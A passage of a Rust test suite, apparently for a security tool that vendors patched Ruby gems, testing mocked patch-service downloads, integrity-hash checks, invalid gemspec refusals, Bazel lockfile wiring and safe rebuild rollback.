    const SERVICE_STUB_NATIVE: &[u8] = b"Gem::Specification.new do |s|\n  s.name = \"rack\".freeze\n  s.version = \"3.2.6\".freeze\n  s.extensions = [\"ext/rack/extconf.rb\"]\nend\n";
    /// A DEFECTIVE stub shape: it never assigns the rubygems-required
    /// `summary` / `authors` (nor `licenses`), so bundler's path-source
    /// validation rejects it and every post-vendor `bundle install` exits 1.
    const SERVICE_STUB_INVALID: &[u8] = b"# -*- encoding: utf-8 -*-\n# stub: rack 3.2.6 ruby lib\n\nGem::Specification.new do |s|\n  s.name = \"rack\".freeze\n  s.version = \"3.2.6\".freeze\n  s.require_paths = [\"lib\".freeze]\nend\n";

    fn sri_sha512(bytes: &[u8]) -> String {
        use base64::Engine as _;
        use sha2::{Digest as _, Sha512};
        format!(
            "sha512-{}",
            base64::engine::general_purpose::STANDARD.encode(Sha512::digest(bytes))
        )
    }

    fn gem_service_cfg(uri: &str, source: VendorSource, offline: bool) -> VendorServiceConfig {
        VendorServiceConfig {
            maven_config: None,
            source,
            client: Some(
                ApiClient::new(ApiClientOptions {
                    api_url: uri.to_string(),
                    api_token: Some("sktsec_placeholder_value_for_tests_api".into()),
                    route: crate::api::client::ApiRoute::org("acme"),
                })
                .with_vendor_retry(crate::api::client::VendorRetryPolicy::none()),
            ),
            use_public_proxy: false,
            vendor_url: None,
            patch_server_url: None,
            patch_server_origins: Vec::new(),
            offline,
        }
    }

    /// Build a `.gem` (uncompressed outer tar holding `data.tar.gz` +
    /// `metadata.gz`). `data_files` are the inner data.tar.gz entries at the
    /// root (no prefix dir), as a real `.gem` carries them.
    pub(super) fn make_gem(data_files: &[(&str, &[u8])]) -> Vec<u8> {
        use std::io::Write as _;
        let mut data_tar = tar::Builder::new(Vec::new());
        for (rel, content) in data_files {
            let mut h = tar::Header::new_gnu();
            h.set_size(content.len() as u64);
            h.set_mode(0o644);
            h.set_cksum();
            data_tar.append_data(&mut h, rel, *content).unwrap();
        }
        let data_tar = data_tar.into_inner().unwrap();
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        enc.write_all(&data_tar).unwrap();
        let data_gz = enc.finish().unwrap();
        // A token metadata.gz: the CLI service path never reads it (it uses the
        // served stub), but a real `.gem` always carries one.
        let mut menc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        menc.write_all(b"--- !ruby/object:Gem::Specification\nname: rack\n")
            .unwrap();
        let metadata_gz = menc.finish().unwrap();
        let mut outer = tar::Builder::new(Vec::new());
        for (name, bytes) in [
            ("metadata.gz", metadata_gz.as_slice()),
            ("data.tar.gz", data_gz.as_slice()),
        ] {
            let mut h = tar::Header::new_gnu();
            h.set_size(bytes.len() as u64);
            h.set_mode(0o644);
            h.set_cksum();
            outer.append_data(&mut h, name, bytes).unwrap();
        }
        outer.into_inner().unwrap()
    }

    /// Mount the two-step granted flow: POST returns the `.gem` (tarball) and,
    /// when `stub` is `Some`, the `gem-stub-gemspec` second artifact; GET serves
    /// each artifact's bytes. `gem_sha512` / the stub's advertised sha512 are
    /// passed explicitly so a test can advertise a WRONG hash.
    async fn mount_gem_granted(
        server: &wiremock::MockServer,
        gem_bytes: &[u8],
        gem_sha512: &str,
        stub: Option<(&[u8], &str)>,
    ) {
        mount_gem_granted_as(server, UUID, gem_bytes, gem_sha512, stub).await;
    }

    /// [`mount_gem_granted`] for the patch `uuid`.
    async fn mount_gem_granted_as(
        server: &wiremock::MockServer,
        uuid: &str,
        gem_bytes: &[u8],
        gem_sha512: &str,
        stub: Option<(&[u8], &str)>,
    ) {
        use wiremock::matchers::{method, path};
        use wiremock::{Mock, ResponseTemplate};
        let gem_path = format!("/patch/gem/rack/3.2.6/tok/{uuid}/rack-3.2.6.gem");
        let gem_url = format!("{}{gem_path}", server.uri());
        let mut artifacts = vec![serde_json::json!({
            "kind": "tarball", "url": gem_url,
            "integrity": { "sha512": gem_sha512 }
        })];
        let stub_path = format!("/patch/gem/rack/3.2.6/tok/{uuid}/rack-3.2.6.gemspec");
        if let Some((stub_bytes, stub_sha512)) = stub {
            let stub_url = format!("{}{stub_path}", server.uri());
            artifacts.push(serde_json::json!({
                "kind": "gem-stub-gemspec", "url": stub_url,
                "integrity": { "sha512": stub_sha512 }
            }));
            Mock::given(method("GET"))
                .and(path(stub_path.clone()))
                .respond_with(ResponseTemplate::new(200).set_body_bytes(stub_bytes.to_vec()))
                .mount(server)
                .await;
        }
        Mock::given(method("POST"))
            .and(path("/v0/orgs/acme/patches/package"))
            .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
                "results": { uuid: {
                    "status": "granted",
                    "url": gem_url,
                    "purl": PURL,
                    "artifacts": artifacts
                }}
            })))
            .mount(server)
            .await;
        Mock::given(method("GET"))
            .and(path(gem_path))
            .respond_with(ResponseTemplate::new(200).set_body_bytes(gem_bytes.to_vec()))
            .mount(server)
            .await;
    }

    async fn mount_gem_status(server: &wiremock::MockServer, status: &str) {
        use wiremock::matchers::{method, path};
        use wiremock::{Mock, ResponseTemplate};
        Mock::given(method("POST"))
            .and(path("/v0/orgs/acme/patches/package"))
            .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
                "results": { UUID: { "status": status, "url": null, "artifacts": [] } }
            })))
            .mount(server)
            .await;
    }

    /// An `installed_dir` that does NOT exist on disk but is named `<leaf>` (so
    /// the platform-gem check passes): the service path must need no local copy.
    fn missing_install(root: &Path) -> PathBuf {
        root.join("no-such-install/rack-3.2.6")
    }

    fn copy_lib(root: &Path) -> PathBuf {
        root.join(format!(".socket/vendor/gem/{UUID}/rack-3.2.6/lib/rack.rb"))
    }

    fn copy_gemspec(root: &Path) -> PathBuf {
        root.join(format!(".socket/vendor/gem/{UUID}/rack-3.2.6/rack.gemspec"))
    }

    /// Service success: the prebuilt `.gem` is extracted into the copy dir, the
    /// served stub is written as `rack.gemspec` BYTE-VERBATIM (a valid stub —
    /// one assigning `summary`/`authors` — must pass the required-attribute
    /// validation untouched), the Gemfile + lock are wired, and a
    /// `vendor_prebuilt_downloaded` advisory is emitted — WITHOUT a local
    /// install (a deliberately-missing `installed_dir`).
    #[tokio::test]
    async fn service_success_extracts_gem_and_wires_lock() {
        let (_tmp, root, _installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &missing_install(&root),
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let (result, entry, warnings) = unwrap_done(outcome);
        assert!(result.success, "{:?}", result.error);
        assert!(entry.is_some());
        assert_eq!(tokio::fs::read(copy_lib(&root)).await.unwrap(), PATCHED);
        assert_eq!(
            tokio::fs::read(copy_gemspec(&root)).await.unwrap(),
            SERVICE_STUB
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            expected_lock_direct()
        );
        assert!(warnings
            .iter()
            .any(|w| w.code == "vendor_prebuilt_downloaded"));
    }

    /// A gem whose `Gemfile` and lock a Bazel hub reads is committed as its
    /// archive ([`bazel`]): the pair names it by a `file:` source, a later
    /// run is in sync, a gem that went missing is written again and held
    /// to the lock, a newer patch takes the source over, and the revert
    /// puts the pair back. A `gem_checksums` entry for other bytes declines
    /// the gem once its bytes are known, with nothing written.
    #[tokio::test]
    #[serial_test::serial]
    async fn a_gem_of_a_lock_a_bazel_hub_reads_is_committed_as_its_archive() {
        let _unset = crate::test_env::EnvGuard::unset(super::super::refusals::ALLOW_IN_BAZEL_ENV);
        let sums = "CHECKSUMS\n  puma (6.4.2) sha256=aa\n  rack (3.2.6) sha256=bb\n\nBUNDLED WITH";
        // A Bundler that a hub was built with.
        let lock = LOCK_DIRECT.replace("BUNDLED WITH", sums);
        let lock = lock.replace("   2.5.22\n", "   2.6.9\n");
        assert!(lock.ends_with("BUNDLED WITH\n   2.6.9\n"), "{lock}");
        let (_tmp, root, _installed, blobs, record) = fixture(GEMFILE_DIRECT, &lock).await;
        let module = "ruby = use_extension(\"@rules_ruby//ruby:extensions.bzl\", \"ruby\")\n\
                      ruby.bundle_fetch(name = \"b\", gemfile = \"//:Gemfile\", gemfile_lock = \
                      \"//:Gemfile.lock\"SUMS)\n";
        let write = |file: &str, text: &str| std::fs::write(root.join(file), text).unwrap();
        let read = |file: &str| std::fs::read_to_string(root.join(file)).unwrap();
        write("MODULE.bazel", &module.replace("SUMS", ""));
        write(".bazelversion", "8.8.2\n");
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sum = crate::utils::digest::sha256_hex_of(&gem);
        let server = wiremock::MockServer::start().await;
        let stub = Some((SERVICE_STUB, sri_sha512(SERVICE_STUB)));
        let stub = stub.as_ref().map(|(bytes, sri)| (*bytes, sri.as_str()));
        mount_gem_granted(&server, &gem, &sri_sha512(&gem), stub).await;
        let sources = PatchSources::blobs_only(&blobs);
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);
        let run = |record: &PatchRecord, dry_run: bool, cfg: &VendorServiceConfig| {
            let (record, cfg) = (record.clone(), cfg.clone());
            let (root, sources) = (root.clone(), sources.clone());
            async move {
                let at = "2026-06-09T00:00:00Z";
                let install = missing_install(&root);
                crate::vendor::test_support::vendor_gem(
                    PURL,
                    &install,
                    &root,
                    &record,
                    &sources,
                    at,
                    dry_run,
                    false,
                    Some(&cfg),
                )
                .await
            }
        };
        let archive =
            |uuid: &str| root.join(format!(".socket/vendor/gem/{uuid}/gems/rack-3.2.6.gem"));
        let source = |uuid: &str| format!("file:.socket/vendor/gem/{uuid}/");

        // An entry of the call for the upstream gem: declined, nothing
        // written. A dry run says the same.
        let pinned = format!(
            ", gem_checksums = {{\"rack-3.2.6\": \"{}\"}}",
            "c".repeat(64)
        );
        write("MODULE.bazel", &module.replace("SUMS", &pinned));
        for dry_run in [true, false] {
            let (code, detail) = unwrap_refused(run(&record, dry_run, &cfg).await);
            assert_eq!(code, "vendor_gem_bazel_hub");
            assert!(
                detail.contains(&sum) && detail.contains("rack-3.2.6"),
                "{detail}"
            );
            assert_eq!([read(GEMFILE), read(GEMFILE_LOCK)], [GEMFILE_DIRECT, &lock]);
            assert!(!root.join(".socket").exists());
        }
        write("MODULE.bazel", &module.replace("SUMS", ""));

        // A gem that does not hold the patched file is not committed.
        let other = wiremock::MockServer::start().await;
        let unpatched = make_gem(&[("lib/rack.rb", PRISTINE)]);
        mount_gem_granted(&other, &unpatched, &sri_sha512(&unpatched), stub).await;
        let unpatched = gem_service_cfg(&other.uri(), VendorSource::Service, false);
        let (code, _) = unwrap_refused(run(&record, false, &unpatched).await);
        assert_eq!(code, "vendor_prebuilt_required");
        assert!(!root.join(".socket").exists() && read(GEMFILE_LOCK) == lock);

        // A dry run writes nothing; the run commits the gem and names it.
        let (result, entry, _) = unwrap_done(run(&record, true, &cfg).await);
        assert!(result.success && entry.is_none() && !root.join(".socket").exists());
        let (result, entry, warnings) = unwrap_done(run(&record, false, &cfg).await);
        let first = entry.expect("an entry");
        assert!(result.success, "{:?}", result.error);
        assert_eq!(std::fs::read(archive(UUID)).unwrap(), gem);
        let rel = format!(".socket/vendor/gem/{UUID}/gems/rack-3.2.6.gem");
        assert_eq!(
            (first.artifact.path.as_str(), first.artifact.sha256.as_str()),
            (rel.as_str(), sum.as_str())
        );
        let declared = format!("gem \"rack\", \"~> 3.1\", source: \"{}\"\n", source(UUID));
        assert!(read(GEMFILE).ends_with(&declared), "{}", read(GEMFILE));
        let section = format!(
            "GEM\n  remote: {}\n  specs:\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n\n",
            source(UUID)
        );
        let wired = read(GEMFILE_LOCK);
        assert!(wired.starts_with(&section), "{wired}");
        assert!(wired.contains(&format!("  rack (~> 3.1)!\n\nCHECKSUMS\n  puma (6.4.2) sha256=aa\n  rack (3.2.6) sha256={sum}\n")), "{wired}");
        assert!(
            warnings.iter().any(|w| w.code == bazel::ADVISORY),
            "{warnings:?}"
        );
        assert!(root
            .join(format!(".socket/vendor/gem/{UUID}/.gitignore"))
            .exists());

        // In sync: nothing to record, nothing to say.
        let (result, entry, warnings) = unwrap_done(run(&record, false, &cfg).await);
        assert!(
            result.success && entry.is_none() && warnings.is_empty(),
            "{warnings:?}"
        );

        // The gem is gone: written again, with the pair as it is. One the
        // lock does not pin is not written.
        std::fs::remove_file(archive(UUID)).unwrap();
        let (_, entry, warnings) = unwrap_done(run(&record, false, &cfg).await);
        assert!(entry.is_some_and(|entry| entry.wiring.is_empty()));
        assert!(
            warnings.iter().any(|w| w.code == "vendor_artifact_rebuilt"),
            "{warnings:?}"
        );
        assert_eq!(std::fs::read(archive(UUID)).unwrap(), gem);
        assert_eq!(read(GEMFILE_LOCK), wired);
        std::fs::remove_file(archive(UUID)).unwrap();
        write(GEMFILE_LOCK, &wired.replace(&sum, &"d".repeat(64)));
        let (code, detail) = unwrap_refused(run(&record, false, &cfg).await);
        assert_eq!(code, "vendor_gem_bazel_hub");
        assert!(
            detail.contains("Gemfile.lock holds rack 3.2.6 to sha256"),
            "{detail}"
        );
        assert!(!archive(UUID).exists());
        write(GEMFILE_LOCK, &wired);
        unwrap_done(run(&record, false, &cfg).await);

        // A newer patch of the gem takes the source over, and its entry,
        // with what the caller carries forward, reverts to the first pair.
        let newer_gem = make_gem(&[("lib/rack.rb", PATCHED), ("lib/more.rb", b"more\n")]);
        let newer = PatchRecord {
            uuid: UUID2.to_string(),
            ..record.clone()
        };
        let second = wiremock::MockServer::start().await;
        mount_gem_granted_as(&second, UUID2, &newer_gem, &sri_sha512(&newer_gem), stub).await;
        let cfg2 = gem_service_cfg(&second.uri(), VendorSource::Service, false);
        let (result, entry, _) = unwrap_done(run(&newer, false, &cfg2).await);
        assert!(result.success, "{:?}", result.error);
        let mut entry = entry.expect("an entry");
        assert_eq!(std::fs::read(archive(UUID2)).unwrap(), newer_gem);
        let pair = read(GEMFILE) + &read(GEMFILE_LOCK);
        assert!(
            pair.contains(&source(UUID2)) && !pair.contains(&source(UUID)),
            "{pair}"
        );
        crate::vendor::state::carry_forward_wiring(&first, &mut entry);
        let outcome = revert_gem(&entry, &root, false).await;
        assert!(
            outcome.success && outcome.warnings.is_empty(),
            "{outcome:?}"
        );
        assert_eq!([read(GEMFILE), read(GEMFILE_LOCK)], [GEMFILE_DIRECT, &lock]);
        assert!(!archive(UUID2).exists());
    }

    /// `service` mode + a `.gem` integrity mismatch hard-fails; nothing wired.
    #[tokio::test]
    async fn service_gem_integrity_mismatch_hard_fails() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let wrong = sri_sha512(b"different bytes");
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &wrong, Some((SERVICE_STUB, &stub_sri))).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &installed,
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let (code, _) = unwrap_refused(outcome);
        assert_eq!(code, "vendor_prebuilt_integrity_mismatch");
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
        // The lock is untouched.
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// `service` mode + a stub integrity mismatch hard-fails.
    #[tokio::test]
    async fn service_stub_integrity_mismatch_hard_fails() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let wrong_stub = sri_sha512(b"not the stub");
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &wrong_stub))).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &installed,
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let (code, _) = unwrap_refused(outcome);
        assert_eq!(code, "vendor_prebuilt_integrity_mismatch");
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
    }

    /// `service` mode + a missing stub artifact hard-fails (old un-rebuilt row /
    /// native gem): the `.gem` is present but no `gem-stub-gemspec` is served.
    #[tokio::test]
    async fn service_stub_missing_service_mode_hard_fails() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, None).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &installed,
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let (code, _) = unwrap_refused(outcome);
        assert_eq!(code, "vendor_prebuilt_required");
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
    }

    #[tokio::test]
    async fn service_stub_missing_miss_refuses() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, None).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &installed,
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let error = crate::vendor::test_support::expect_failure(outcome);
        assert!(
            error.contains("prebuilt") || error.contains("patch service"),
            "{error}"
        );
    }
    /// Explicit `service` mode + a served stub
    /// that never assigns the rubygems-required `summary`/`authors` refuses
    /// with its own `vendor_prebuilt_stub_invalid` code, naming the missing
    /// attributes — writing it verbatim would make every later `bundle install`
    /// exit 1 (all bundler majors validate path-source gemspecs). No partial
    /// artifacts are left and the lock is untouched.
    #[tokio::test]
    async fn service_stub_invalid_service_mode_hard_fails() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB_INVALID);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB_INVALID, &stub_sri))).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &installed,
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let (code, detail) = unwrap_refused(outcome);
        assert_eq!(code, "vendor_prebuilt_stub_invalid");
        assert!(
            detail.contains("summary") && detail.contains("authors"),
            "the refusal must name the missing attributes: {detail}"
        );
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
        // The lock is untouched.
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    #[tokio::test]
    async fn service_stub_invalid_miss_refuses() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB_INVALID);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB_INVALID, &stub_sri))).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &installed,
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let error = crate::vendor::test_support::expect_failure(outcome);
        assert!(
            error.contains("prebuilt") || error.contains("patch service"),
            "{error}"
        );
    }
    #[tokio::test]
    async fn service_stub_invalid_auto_not_installed_refuses_truthfully() {
        let (_tmp, root, _installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB_INVALID);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB_INVALID, &stub_sri))).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &missing_install(&root),
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let (code, detail) = unwrap_refused(outcome);
        assert_eq!(code, "vendor_prebuilt_stub_invalid");
        assert!(
            detail.contains("summary") && detail.contains("authors"),
            "the refusal must carry the served-stub defect: {detail}"
        );
        assert!(
            detail.contains("Retry after the patch service"),
            "the refusal must advise installing the gem: {detail}"
        );
        assert!(
            !detail.contains("--vendor-source=service"),
            "circular advice (service refuses on the same defect): {detail}"
        );
        assert!(!root.join(".socket").exists());
    }

    /// Invalid served stub + explicit `service` + the gem NOT installed: the hard refusal is
    /// the same as the installed case — installation is irrelevant to
    /// `service` mode, which never falls back.
    #[tokio::test]
    async fn service_stub_invalid_service_mode_not_installed_hard_fails() {
        let (_tmp, root, _installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB_INVALID);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB_INVALID, &stub_sri))).await;
        let sources = PatchSources::blobs_only(&blobs);

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &missing_install(&root),
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let (code, detail) = unwrap_refused(outcome);
        assert_eq!(code, "vendor_prebuilt_stub_invalid");
        assert!(
            detail.contains("Retry after the patch service"),
            "the service refusal names the auto/build remedy: {detail}"
        );
        assert!(!root.join(".socket").exists());
    }

    /// The write choke point validates the LOCALLY-derived stub too: a
    /// corrupted `specifications/` stub missing the required attributes is an
    /// honest `gem_spec_invalid` refusal naming the file — never a vendored
    /// copy bundler will reject at install time.
    #[tokio::test]
    async fn local_stub_invalid_refuses_with_gem_spec_invalid() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let spec = installed
            .parent()
            .unwrap()
            .parent()
            .unwrap()
            .join("specifications/rack-3.2.6.gemspec");
        tokio::fs::write(
            &spec,
            "Gem::Specification.new do |s|\n  s.name = \"rack\"\n  s.version = \"3.2.6\"\n  s.require_paths = [\"lib\"]\nend\n",
        )
        .await
        .unwrap();

        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "vendor_prebuilt_stub_invalid");
        assert!(
            detail.contains("summary")
                && detail.contains("authors")
                && detail.contains("served stub gemspec for rack"),
            "the refusal names the file and the missing attributes: {detail}"
        );
        assert!(!root.join(".socket").exists());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// Invalid-stub heal: a project vendored before the stub check carries
    /// the invalid served stub on disk. The idempotent hot path must not re-bless it as
    /// `already_vendored`: the on-disk stub fails the required-attribute bar,
    /// routing into the artifact-only rebuild, which rewrites a valid stub
    /// with the pair edit and the ledger entry untouched.
    #[tokio::test]
    async fn wired_copy_with_invalid_stub_is_rebuilt() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (result, entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        assert!(entry.is_some());
        let gemfile_wired = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock_wired = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();

        // Simulate the pre-fix victim: the served invalid stub on disk.
        tokio::fs::write(copy_gemspec(&root), SERVICE_STUB_INVALID)
            .await
            .unwrap();

        let (result2, entry2, warnings2) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result2.success, "{:?}", result2.error);
        let entry2 = entry2.expect("the rebuild refreshes the ledger fingerprint");
        assert!(
            entry2.wiring.is_empty(),
            "artifact-only rebuild must not re-record wiring: {:?}",
            entry2.wiring
        );
        assert!(
            warnings2
                .iter()
                .any(|w| w.code == "vendor_artifact_rebuilt"),
            "the heal must surface as a rebuild, not a silent no-op: {warnings2:?}"
        );
        assert_eq!(
            tokio::fs::read_to_string(copy_gemspec(&root))
                .await
                .unwrap(),
            GEMSPEC,
            "the invalid on-disk stub must be replaced with the valid local stub"
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE)).await.unwrap(),
            gemfile_wired,
            "the heal must not touch the Gemfile"
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock_wired,
            "the heal must not touch Gemfile.lock"
        );
    }

    /// A failed hot-path artifact rebuild must
    /// never destroy the live-wired vendored copy. Drift the committed copy
    /// (bad merge / hand edit — still buildable: the path source exists and
    /// the stub is valid), then re-run with the patch content unavailable
    /// (empty blobs dir — the offline shape: a drifted file harvests no
    /// blob): the rebuild fails, but the previous — drifted yet buildable —
    /// copy, the marker, the Gemfile, and the lock must all be left exactly
    /// as they were, never a deleted uuid dir under a still-pointing pair
    /// edit.
    #[tokio::test]
    async fn failed_rebuild_preserves_live_wired_copy() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        assert!(e1.is_some());
        let gemfile_wired = tokio::fs::read(root.join(GEMFILE)).await.unwrap();
        let lock_wired = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();

        tokio::fs::write(copy_lib(&root), b"drifted but buildable\n")
            .await
            .unwrap();

        let empty = root.join(".socket/empty-blobs");
        tokio::fs::create_dir_all(&empty).await.unwrap();
        let (r2, e2, _) = crate::vendor::test_support::expect_failed(
            run_vendor(&root, &empty, &installed, &record, false).await,
        );
        assert!(!r2.success, "rebuild must fail without patch content");
        assert!(e2.is_none());

        // The live-wired state is untouched: copy, marker, Gemfile, lock.
        assert_eq!(
            tokio::fs::read(copy_lib(&root)).await.unwrap(),
            b"drifted but buildable\n",
            "the previous committed copy must survive a failed rebuild"
        );
        assert!(
            root.join(format!(".socket/vendor/gem/{UUID}/{VENDOR_MARKER_FILE}"))
                .exists(),
            "marker must survive"
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE)).await.unwrap(),
            gemfile_wired,
            "Gemfile untouched"
        );
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock_wired,
            "lock untouched"
        );
        // And the failed rebuild's swap siblings never leak into the uuid dir.
        let uuid_dir = root.join(format!(".socket/vendor/gem/{UUID}"));
        let mut rd = tokio::fs::read_dir(&uuid_dir).await.unwrap();
        while let Some(e) = rd.next_entry().await.unwrap() {
            let n = e.file_name().to_string_lossy().into_owned();
            assert!(!n.contains("socket-stage"), "stage litter: {n}");
            assert!(!n.contains("socket-old"), "backup litter: {n}");
        }
    }

    /// The swap itself must never leave less recoverable state than it
    /// started with. Force the stage rename to fail (stage absent — the same
    /// io::Error surface as a Windows file lock) with a live copy in place:
    /// the old copy must be restored byte-identical, with no backup parked
    /// beside it.
    #[tokio::test]
    async fn swap_failure_restores_previous_copy() {
        let dir = tempfile::tempdir().unwrap();
        let copy = dir.path().join("rack-3.2.6");
        tokio::fs::create_dir_all(copy.join("lib")).await.unwrap();
        tokio::fs::write(copy.join("lib/rack.rb"), b"live\n")
            .await
            .unwrap();

        let stage = stage_dir_for(&copy);
        assert!(
            swap_stage_into_place(&stage, &copy).await.is_err(),
            "swapping a missing stage must fail"
        );
        assert_eq!(
            tokio::fs::read(copy.join("lib/rack.rb")).await.unwrap(),
            b"live\n",
